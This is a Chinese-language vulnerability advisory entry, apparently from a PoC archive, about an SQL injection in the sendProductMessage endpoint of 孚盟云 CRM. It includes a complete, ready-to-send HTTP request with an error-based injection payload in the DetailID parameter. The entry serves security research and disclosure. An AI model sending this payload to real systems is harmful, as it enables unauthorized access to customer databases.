---
title: 孚盟云CRM /m/Dingding/Ajax/AjaxFormDefault.ashx sendProductMessage SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 孚盟云
product: 孚盟云CRM
published: '2026-03-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/qVIaPXgBx7_SmLx25WqZqbORnUeXxdk-PR3O7VGqO9hMYFZjboM5Lx8I6wnwyPerZs54qXCqOgp-gRpsTD1sEy6HpS2i8fglG52_xK61pS724uMzTbz-YlTVUljD_9o76YCd0PTNl5yeJ70
references:
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxFormDefault-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AD%9A%E7%9B%9F%E4%BA%91/%E5%AD%9A%E7%9B%9F%E4%BA%91%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ajaxsenddingdingmessage%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/2
---

# 孚盟云CRM /m/Dingding/Ajax/AjaxFormDefault.ashx sendProductMessage SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qVIaPXgBx7_SmLx25WqZqbORnUeXxdk-PR3O7VGqO9hMYFZjboM5Lx8I6wnwyPerZs54qXCqOgp-gRpsTD1sEy6HpS2i8fglG52_xK61pS724uMzTbz-YlTVUljD_9o76YCd0PTNl5yeJ70) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云CRM
- **收录日期**：2026-03-09
- **PoC 状态**：Public

## 描述

孚盟云 CRM 系统中，/m/Dingding/Ajax/AjaxFormDefault.ashx 接口的 sendProductMessage 方法存在 SQL 注入漏洞，该接口在处理用户传入参数时未进行有效的过滤和参数化处理，攻击者可构造恶意 SQL 语句注入后台数据库查询，从而在未授权的情况下获取数据库中的敏感信息。

## PoC

```http
POST /m/Dingding/Ajax/AjaxFormDefault.ashx HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 102
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Accept-Encoding: gzip
Connection: close

action=sendProductMessage&DetailID=' and 1=CONVERT(int,char(126)%2bchar(78)%2bchar(106)%2bchar(126))--
```

独立文件：[`pocs/2026/2026_孚盟云crm-m-dingding-ajax-ajaxformdefault-ashx-sendproductmessage-sql-注入漏洞.http`](../../pocs/2026/2026_孚盟云crm-m-dingding-ajax-ajaxformdefault-ashx-sendproductmessage-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/fumacrm-Dingding-Ajax-AjaxFormDefault-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AD%9A%E7%9B%9F%E4%BA%91/%E5%AD%9A%E7%9B%9F%E4%BA%91%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ajaxsenddingdingmessage%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_41904294/article/details/135708887
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E5%AD%9A%E7%9B%9F%E4%BA%91-AjaxMethod.ashx-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5/page/2
